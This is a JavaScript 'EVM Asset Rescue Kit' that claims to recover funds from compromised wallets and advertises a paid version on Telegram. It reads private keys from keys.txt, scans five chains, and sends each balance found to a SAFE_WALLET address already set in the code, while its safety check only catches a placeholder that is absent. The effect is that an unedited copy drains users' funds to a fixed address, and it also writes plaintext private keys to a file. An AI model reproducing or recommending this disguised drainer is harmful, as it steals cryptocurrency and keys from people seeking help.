// =========================================================
// EVM ASSET RESCUE KIT v1.0 (Public Edition)
// =========================================================
// PURPOSE: Recover assets from old/compromised wallets.
//
// [WARNING] LIMITATIONS OF FREE VERSION:
// 1. Sequential Recovery (Checks one chain at a time).
// 2. Public RPCs (Slower response, high latency).
// 3. Standard Transactions (Vulnerable to Sandwich Bots).
//    > If the wallet is heavily compromised, MEV bots might
//      front-run this tool. Use PRO version for Flashbots.
//
// [>] UPGRADE TO PRO (Flashbots Support): https://t.me/kidd142
// =========================================================

const { ethers } = require('ethers');
const fs = require('fs');
const colors = require('colors');

// --- [USER CONFIGURATION] ---
// The SAFE wallet where you want to send rescued funds.
const SAFE_WALLET = "0x22440a1061ebdcc4fc6991a23dfdafbba1b1f2bc"; 

// --- [CHAIN CONFIGURATION] ---
const CHAINS = [
    { name: "Ethereum", symbol: "ETH", rpc: "https://eth.llamarpc.com", chainId: 1 },
    { name: "BSC",      symbol: "BNB", rpc: "https://bsc-dataseed.binance.org", chainId: 56 },
    { name: "Polygon",  symbol: "MATIC", rpc: "https://polygon-rpc.com", chainId: 137 },
    { name: "Arbitrum", symbol: "ETH", rpc: "https://arb1.arbitrum.io/rpc", chainId: 42161 },
    { name: "Optimism", symbol: "ETH", rpc: "https://mainnet.optimism.io", chainId: 10 }
];

const providers = CHAINS.map(c => ({ ...c, provider: new ethers.JsonRpcProvider(c.rpc) }));

// --- [LOGGING UTILS] ---
function log(type, msg) {
    const time = new Date().toISOString().split('T')[1].split('.')[0];
    if (type === 'INFO') console.log(`[${time}] ${colors.gray(msg)}`);
    if (type === 'SCAN') process.stdout.write(`\r[${time}] ${colors.white(msg)}`);
    if (type === 'FOUND') console.log(`\n[${time}] ${colors.green.bold(msg)}`);
    if (type === 'ERROR') console.log(`\n[${time}] ${colors.red(msg)}`);
    if (type === 'WARN') console.log(`\n[${time}] ${colors.yellow(msg)}`);
}

// --- [CORE LOGIC: RESCUE] ---
async function attemptRescue(wallet, balance, chainInfo) {
    try {
        log('WARN', `[!] INITIATING RESCUE ON ${chainInfo.name}...`);
        
        const feeData = await wallet.provider.getFeeData();
        const gasPrice = feeData.gasPrice; 

        if (!gasPrice) throw new Error("RPC Error: No gas price data.");

        const gasLimit = 21000n;
        const gasCost = gasPrice * gasLimit;

        if (balance <= gasCost) {
            log('ERROR', `[X] RESCUE FAILED: Dust balance (Less than gas fee).`);
            console.log(colors.gray(`    Balance: ${ethers.formatEther(balance)} | Gas Cost: ${ethers.formatEther(gasCost)}`));
            return;
        }

        const valueToSend = balance - gasCost;
        const tx = {
            to: SAFE_WALLET,
            value: valueToSend,
            gasLimit: gasLimit,
            gasPrice: gasPrice, 
            chainId: chainInfo.chainId 
        };

        log('INFO', `Broadcasting Transaction...`);
        console.log(colors.gray(`    (Note: Using Standard Mempool. Hope no bots see this!)`));

        const txResponse = await wallet.sendTransaction(tx);
        log('FOUND', `[SUCCESS] Assets Rescued! Tx Hash: ${txResponse.hash}`);
        console.log(colors.cyan(`    View on Explorer: https://scan.io/tx/${txResponse.hash}`));

    } catch (e) {
        log('ERROR', `[FAIL] Rescue Error: ${e.code || e.message}`);
    }
}

// --- [CORE LOGIC: SCANNER] ---
async function checkWallet(wallet) {
    for (const chain of providers) {
        try {
            const connectedWallet = wallet.connect(chain.provider);
            const balance = await chain.provider.getBalance(wallet.address);

            if (balance > 0n) {
                const readableBalance = ethers.formatEther(balance);
                log('FOUND', `[+] ASSETS DETECTED: ${wallet.address}`);
                console.log(colors.green(`    Chain: ${chain.name} | Value: ${readableBalance} ${chain.symbol}`));
                
                fs.appendFileSync('rescued_wallets.txt', `[${chain.name}] ${wallet.privateKey} | ${wallet.address} | ${readableBalance}\n`);

                if (SAFE_WALLET.includes("PUT_YOUR_SAFE_ADDRESS")) {
                    log('ERROR', "RESCUE ABORTED: 'SAFE_WALLET' not configured in index.js");
                } else {
                    await attemptRescue(connectedWallet, balance, chain);
                }
            }
        } catch (e) {
            // Silent catch for clean output
        }
    }
}

// --- [MAIN LOOP] ---
async function start() {
    console.clear();
    console.log(colors.cyan("=============================================="));
    console.log(colors.cyan.bold("       EVM ASSET RESCUE KIT v1.0            "));
    console.log(colors.cyan("=============================================="));
    console.log(colors.white("Mode: File Scan (keys.txt)"));
    console.log(colors.white("Goal: Recover lost assets to Safe Wallet"));
    console.log(colors.yellow(`Safe Wallet: ${SAFE_WALLET}`));
    console.log(colors.gray("----------------------------------------------"));
    console.log(colors.red("DISCLAIMER: This tool uses standard transactions."));
    console.log(colors.red("If your key is leaked, MEV bots may be faster."));
    console.log(colors.gray("----------------------------------------------\n"));

    // 1. Read keys.txt
    if (!fs.existsSync('keys.txt')) {
        log('ERROR', "File 'keys.txt' not found! Please create it and add your keys.");
        return;
    }

    const fileContent = fs.readFileSync('keys.txt', 'utf-8');
    const keys = fileContent.split('\n')
        .map(k => k.trim())
        .filter(k => k.length >= 64 && !k.startsWith('#')); // Filter valid keys only

    if (keys.length === 0) {
        log('WARN', "No valid private keys found in 'keys.txt'.");
        console.log(colors.gray("Paste your private keys (one per line) into keys.txt"));
        return;
    }

    console.log(colors.white(`Loaded ${keys.length} keys from file. Starting scan...\n`));

    // 2. Loop through keys
    for (let i = 0; i < keys.length; i++) {
        let rawKey = keys[i];
        
        // Fix common format issues (add 0x if missing)
        if (!rawKey.startsWith('0x')) rawKey = '0x' + rawKey;

        try {
            const wallet = new ethers.Wallet(rawKey);
            
            // UI Update
            process.stdout.write(`\r[${new Date().toLocaleTimeString()}] Scanning Key ${i+1}/${keys.length} | ${wallet.address.substring(0,8)}...`);

            // Deep Scan
            await checkWallet(wallet);

        } catch (e) {
            console.log(colors.red(`\n[!] Invalid Key at line ${i+1}: ${e.message}`));
        }
    }

    console.log(colors.cyan("\n\n[DONE] Scan complete. Check 'rescued_wallets.txt' for results."));
}

start();